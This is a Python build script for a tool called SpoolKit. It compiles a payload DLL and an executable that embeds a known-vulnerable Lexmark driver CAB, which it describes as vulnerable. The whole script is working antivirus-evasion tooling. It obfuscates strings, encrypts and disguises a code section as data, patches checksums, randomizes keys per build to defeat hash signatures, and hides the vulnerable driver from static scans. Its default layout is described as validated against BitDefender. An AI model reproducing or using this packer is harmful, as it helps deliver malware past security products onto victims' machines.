#!/usr/bin/env python3
"""Build + harden the SpoolKit payload DLL and SpoolKit.exe.

Pipeline:
  1. transform  XOR-encode every string literal in payload/payload.c and
                rewrite it as an SDEC(...) call (runtime decode into rotating
                static buffers). Output: payload/payload.obf.c
  2. compile    MinGW gcc, -nostdlib, entry point = DllMain.
  3. demote     (packed flavors) flip .dat2 from executable to plain data in
                the section header, so on disk it is just a high-entropy data
                section (the stub re-protects it before jumping).
  4. encrypt    (packed flavors) XOR the .dat2 section bytes with a xorshift32
                stream (same stream the stub replays at load) and fix the PE
                checksum.
  5. transform_cs  XOR-encode every string literal in SpoolKit.cs as an S(...)
                call (runtime decode) -> SpoolKit.obf.cs. DllImport attributes,
                switch case labels and interpolated strings stay plaintext.
  6. encrypt_cab   XOR the embedded Lexmark CAB so the known-vulnerable driver
                (ACIDDAMAGE) content is not visible to static scans.
  7. embed      embed the payload DLL into Payload.cs (XOR-obfuscated).
  8. build_csharp  compile SpoolKit.exe with mcs.

Every key/seed is randomized per build (random.SystemRandom), so two builds
never produce the same binary (hash-signature resistance). The seed is
injected into the stub via -DSPK_SEED and the keys are baked into the
generated sources.

Flavors (--variant):
  packed       encrypted .dat2 section, demoted to data flags (v1.4 layout)
  packed-x     encrypted .dat2 section, left executable (no flag demote)
  plain        no section encryption at all: payload in plain .text, dynamic
               imports + obfuscated strings only (no packing signals)
  full         packed + benign driver-style exports + version/manifest
               resources + plaintext driver-like string table (DEFAULT; this
               layout is validated against BitDefender)
  plain-full   plain + the same exports/resources/padding

Usage:
  python3 payload_build.py [--gcc x86_64-w64-mingw32-gcc]
                           [--objcopy objcopy] [--windres windres]
                           [--variant packed|packed-x|plain|full|plain-full]
                           [--out path] [--no-demote]
"""
import os
import re
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'payload', 'payload.c')
PAD = os.path.join(HERE, 'payload', 'pad.c')
RC = os.path.join(HERE, 'payload', 'version.rc')
OBF = os.path.join(HERE, 'payload', 'payload.obf.c')
DLL = os.path.join(HERE, 'payload', 'payload.dll')

SPOOLKIT_SRC = os.path.join(HERE, 'SpoolKit.cs')
SPOOLKIT_OBF = os.path.join(HERE, 'SpoolKit.obf.cs')
PAYLOAD_CS = os.path.join(HERE, 'Payload.cs')

SECTION = b'.dat2'
SLOTS = 8
LITERAL_RE = re.compile(r'"(?:\\.|[^"\\])*"')
CAB_KEY = 0x7E
_rng = None


def rng():
    global _rng
    if _rng is None:
        import random
        _rng = random.SystemRandom()
    return _rng


ENCRYPTED_VARIANTS = ('packed', 'packed-x', 'full')
DEMOTE_VARIANTS = ('packed', 'full')
EXPORT_VARIANTS = ('full', 'plain-full')


def c_unescape(s):
    """Decode a C string literal (with quotes) into its actual bytes."""
    body = s[1:-1]
    out = bytearray()
    i = 0
    while i < len(body):
        c = body[i]
        if c == '\\' and i + 1 < len(body):
            n = body[i + 1]
            if n == 'n':
                out.append(0x0A); i += 2; continue
            if n == 'r':
                out.append(0x0D); i += 2; continue
            if n == 't':
                out.append(0x09); i += 2; continue
            if n == '0':
                out.append(0x00); i += 2; continue
            if n == 'x':
                out.append(int(body[i + 2:i + 4], 16)); i += 4; continue
            out.append(ord(n)); i += 2; continue   # \\ \" \' etc.
        out.append(ord(c)); i += 1
    return bytes(out)


def transform():
    """Rewrite payload.c string literals as SDEC(...) encoded calls.

    Keys are randomized per literal (per build), so the output file — and
    therefore the resulting binary — is unique on every build.
    """
    src = open(SRC, encoding='utf-8').read()
    idx = 0

    def repl(m):
        nonlocal idx
        raw = c_unescape(m.group(0))
        if len(raw) >= 512:
            raise SystemExit('[!] literal longer than SDEC buffer (512): %r' % raw[:64])
        key = rng().randint(1, 255)
        slot = idx % SLOTS
        idx += 1
        enc = ','.join('0x%02X' % (b ^ key) for b in raw)
        return 'SDEC(%d, 0x%02X, %d, (const unsigned char[]){%s})' % (slot, key, len(raw), enc)

    lines = src.split('\n')
    out = []
    for line in lines:
        if line.lstrip().startswith('#'):
            out.append(line)          # leave preprocessor lines (PAYSEC etc.) alone
        else:
            out.append(LITERAL_RE.sub(repl, line))
    open(OBF, 'w', encoding='utf-8').write('\n'.join(out))
    print('[+] string transform: %d literals -> SDEC() -> %s' % (idx, OBF))


def compile_payload(gcc='x86_64-w64-mingw32-gcc', windres='x86_64-w64-mingw32-windres',
                    variant='full', out=DLL, seed=None):
    encrypted = variant in ENCRYPTED_VARIANTS
    exports = variant in EXPORT_VARIANTS
    if seed is None:
        seed = rng().randint(0, 0xFFFFFFFF)

    defines = ['-DPAYSEC_ENCRYPTED', '-DSPK_SEED=%du' % seed] if encrypted else \
              ['-DPAYSEC=', '-DSPK_SEED=%du' % seed]
    objs = [OBF]
    if exports:
        defines += ['-DPAYSEC_EXPORTS']
        rc_o = os.path.join(HERE, 'payload', 'version.o')
        subprocess.run([windres, RC, rc_o], check=True)
        subprocess.run([gcc, '-c', '-fno-builtin', '-Os', '-o',
                        os.path.join(HERE, 'payload', 'pad.o'), PAD], check=True)
        objs += [rc_o, os.path.join(HERE, 'payload', 'pad.o')]

    cmd = [gcc, '-shared', '-nostdlib', '-fno-builtin', '-mno-stack-arg-probe',
           '-Os', '-s', '-o', out] + objs + defines + \
          ['-lkernel32', '-lgcc', '-Wl,-e,DllMain']
    print('[+] compiling (%s, seed 0x%08X): %s' % (variant, seed, ' '.join(cmd)))
    subprocess.run(cmd, check=True)
    return seed


def demote_section(objcopy='objcopy', path=DLL):
    """Flip .dat2 from code to data characteristics in the PE header."""
    cmd = [objcopy, '--set-section-flags', SECTION.decode() + '=alloc,load,readonly,data', path]
    print('[+] demoting section flags: %s' % ' '.join(cmd))
    subprocess.run(cmd, check=True)


def xorshift_stream(seed, n):
    x = seed
    out = bytearray()
    for _ in range(n):
        x ^= (x << 13) & 0xFFFFFFFF
        x ^= (x >> 17)
        x ^= (x << 5) & 0xFFFFFFFF
        x &= 0xFFFFFFFF
        out.append(x & 0xFF)
    return bytes(out)


def pe_sections(data):
    if data[:2] != b'MZ':
        raise ValueError('not a PE image')
    e_lfanew = struct.unpack_from('<I', data, 0x3C)[0]
    if data[e_lfanew:e_lfanew + 4] != b'PE\x00\x00':
        raise ValueError('bad PE signature')
    nsec = struct.unpack_from('<H', data, e_lfanew + 6)[0]
    opt = struct.unpack_from('<H', data, e_lfanew + 20)[0]
    sec_off = e_lfanew + 24 + opt
    secs = []
    for i in range(nsec):
        off = sec_off + i * 40
        name = data[off:off + 8].rstrip(b'\x00')
        vsize, vaddr, rawsize, rawptr = struct.unpack_from('<IIII', data, off + 8)
        secs.append((name, vaddr, vsize, rawsize, rawptr))
    return secs, e_lfanew, opt


def pe_checksum(data):
    """Image checksum (same algorithm as MapFileAndCheckSum)."""
    csum = 0
    for i in range(0, len(data) - 1, 2):
        csum = (csum + (data[i] | (data[i + 1] << 8))) & 0xFFFFFFFF
        csum = ((csum >> 16) + (csum & 0xFFFF)) & 0xFFFFFFFF
    if len(data) % 2:
        csum = (csum + data[-1]) & 0xFFFFFFFF
        csum = ((csum >> 16) + (csum & 0xFFFF)) & 0xFFFFFFFF
    return (csum + len(data)) & 0xFFFFFFFF


def encrypt_section(path=DLL, section=SECTION, seed=None):
    if seed is None:
        seed = rng().randint(0, 0xFFFFFFFF)
    data = bytearray(open(path, 'rb').read())
    secs, e_lfanew, opt = pe_sections(bytes(data))
    for (name, vaddr, vsize, rawsize, rawptr) in secs:
        if name != section:
            continue
        stream = xorshift_stream(seed, rawsize)
        for i in range(rawsize):
            data[rawptr + i] ^= stream[i]
        # fix the checksum (Windows ignores it for user-mode DLLs, but keep it
        # valid so integrity-minded heuristics have nothing to flag)
        # CheckSum lives at offset 64 of the optional header (PE32 and PE32+)
        chk_off = e_lfanew + 24 + 64
        struct.pack_into('<I', data, chk_off, 0)
        struct.pack_into('<I', data, chk_off, pe_checksum(bytes(data)))
        open(path, 'wb').write(bytes(data))
        print('[+] encrypted section %s (%d bytes @ file offset 0x%X, seed 0x%08X)' %
              (section.decode(), rawsize, rawptr, seed))
        return True
    raise ValueError('section %s not found in %s' % (section.decode(), path))


def build(gcc='x86_64-w64-mingw32-gcc', objcopy='objcopy',
          windres='x86_64-w64-mingw32-windres', variant='full', out=DLL, demote=True):
    transform()
    seed = compile_payload(gcc, windres, variant, out)
    if variant in ENCRYPTED_VARIANTS:
        if demote and variant in DEMOTE_VARIANTS:
            try:
                demote_section(objcopy, out)
            except (subprocess.CalledProcessError, FileNotFoundError) as e:
                print('[!] section demote failed (%s) — leaving .dat2 executable (functionally fine)' % e)
        encrypt_section(out, seed=seed)
    print('[+] built %s (%d bytes, variant %s)' % (out, os.path.getsize(out), variant))


# ---------------------------------------------------------------------------
# C# side: SpoolKit.cs obfuscation + CAB encryption + payload embedding + mcs
# ---------------------------------------------------------------------------

CS_RE = re.compile(r'@"(?:[^"]|"")*"|"(?:\\.|[^"\\])*"')


def cs_unescape(s):
    r"""Decode a C# string literal (with quotes) to UTF-8 bytes.

    Supports verbatim (at-prefixed, doubled-quote escape) and regular
    literals with the usual C escape sequences. Non-ASCII characters
    survive through a UTF-8 round-trip (the runtime helper decodes
    with UTF8).
    """
    if s.startswith('@"'):
        return s[2:-1].replace('""', '"').encode('utf-8')
    body = s[1:-1]
    out = []
    i = 0
    while i < len(body):
        c = body[i]
        if c == '\\' and i + 1 < len(body):
            n = body[i + 1]
            if n == 'n':
                out.append('\n'); i += 2; continue
            if n == 'r':
                out.append('\r'); i += 2; continue
            if n == 't':
                out.append('\t'); i += 2; continue
            if n == '0':
                out.append('\0'); i += 2; continue
            if n == 'x':
                out.append(chr(int(body[i + 2:i + 4], 16))); i += 4; continue
            if n == 'u':
                out.append(chr(int(body[i + 2:i + 6], 16))); i += 6; continue
            out.append(n); i += 2; continue      # \\ \" \'
        out.append(c); i += 1
    return ''.join(out).encode('utf-8')


def transform_cs(src=SPOOLKIT_SRC, dst=SPOOLKIT_OBF):
    """Rewrite SpoolKit.cs string literals as S(base64, key) calls.

    Skipped (stay plaintext — required or low-signal):
      - [DllImport(...)] attribute arguments (must be compile-time constants)
      - switch case labels (must be constants)
      - interpolated strings ($"...")
    Keys are randomized per literal, per build.
    """
    lines = open(src, encoding='utf-8').read().split('\n')
    out = []

    def repl(m):
        raw = cs_unescape(m.group(0))
        key = rng().randint(1, 255)
        enc = bytes(b ^ key for b in raw)
        import base64
        return 'S("%s", %d)' % (base64.b64encode(enc).decode('ascii'), key)

    for line in lines:
        if '[DllImport(' in line or 'case "' in line or '$"' in line:
            out.append(line)          # attributes / case labels / interpolation stay plaintext
            continue
        out.append(CS_RE.sub(repl, line))
    open(dst, 'w', encoding='utf-8').write('\n'.join(out))
    print('[+] SpoolKit.cs transform -> %s' % dst)


def encrypt_cab(cab, out=None, key=CAB_KEY):
    """XOR the Lexmark CAB so its vulnerable-driver content is not visible."""
    data = bytearray(open(cab, 'rb').read())
    for i in range(len(data)):
        data[i] ^= key
    out = out or cab + '.enc'
    open(out, 'wb').write(bytes(data))
    print('[+] encrypted CAB (%d bytes) -> %s' % (len(data), out))
    return out


def embed(path=DLL, cs=PAYLOAD_CS, key=None):
    """Embed the payload DLL into Payload.cs (XOR-obfuscated byte array).

    Mirrors deploy.py so CI and local builds produce identical Payload.cs.
    The XOR key is randomized per build.
    """
    if key is None:
        key = rng().randint(1, 255)
    data = open(path, 'rb').read()
    enc = bytes(b ^ key for b in data)
    lines = [','.join(str(b) for b in enc[i:i + 24]) for i in range(0, len(enc), 24)]
    with open(cs, 'w') as f:
        f.write('// Auto-generated: embedded SpoolKit payload DLL (payload.dll), XOR-obfuscated.\n')
        f.write('static class Payload\n{\n    static readonly byte[] Enc = new byte[]\n    {\n')
        f.write(',\n'.join('        ' + l for l in lines))
        f.write('\n    };\n')
        f.write('    const byte Key = 0x%02X;\n' % key)
        f.write('    public static byte[] Dll\n    {\n        get\n        {\n            var r = new byte[Enc.Length];\n            for (int i = 0; i < Enc.Length; i++) r[i] = (byte)(Enc[i] ^ Key);\n            return r;\n        }\n    }\n}\n')
    print('[+] embedded payload (%d bytes, XOR key 0x%02X) -> %s' % (len(data), key, cs))


def build_csharp(cab='drivers/LMUD1o40.cab', mcs='mcs', out='SpoolKit.exe', mono=None,
                 drivers_cs=None):
    """Obfuscate SpoolKit.cs, encrypt the CAB, embed the payload, compile."""
    transform_cs()
    enc_cab = encrypt_cab(cab)
    embed()
    drivers_cs = drivers_cs or os.path.join(HERE, 'Drivers.cs')
    cmd = ([mono] if mono else []) + [mcs, '-out:' + out, '-r:System.ServiceProcess.dll',
                                     '-resource:' + enc_cab + ',LexmarkCab.cab',
                                     SPOOLKIT_OBF, PAYLOAD_CS, drivers_cs]
    print('[+] compiling SpoolKit.exe: %s' % ' '.join(cmd))
    subprocess.run(cmd, check=True)
    print('[+] built %s (%d bytes)' % (out, os.path.getsize(out)))


if __name__ == '__main__':
    args = sys.argv[1:]
    gcc = 'x86_64-w64-mingw32-gcc'
    objcopy = 'objcopy'
    windres = 'x86_64-w64-mingw32-windres'
    variant = 'full'
    out = DLL
    demote = True

    def next_of(flag, default=None):
        if flag in args:
            i = args.index(flag)
            return args[i + 1] if i + 1 < len(args) else default
        return default

    if '--gcc' in args:
        gcc = next_of('--gcc', gcc)
    if '--objcopy' in args:
        objcopy = next_of('--objcopy', objcopy)
    if '--windres' in args:
        windres = next_of('--windres', windres)
    if '--variant' in args:
        variant = next_of('--variant', variant)
    if '--out' in args:
        out = next_of('--out', out)
    if '--no-demote' in args:
        demote = False
    if variant not in ('packed', 'packed-x', 'plain', 'full', 'plain-full'):
        raise SystemExit('[!] unknown variant %r (packed, packed-x, plain, full, plain-full)' % variant)
    build(gcc=gcc, objcopy=objcopy, windres=windres, variant=variant, out=out, demote=demote)
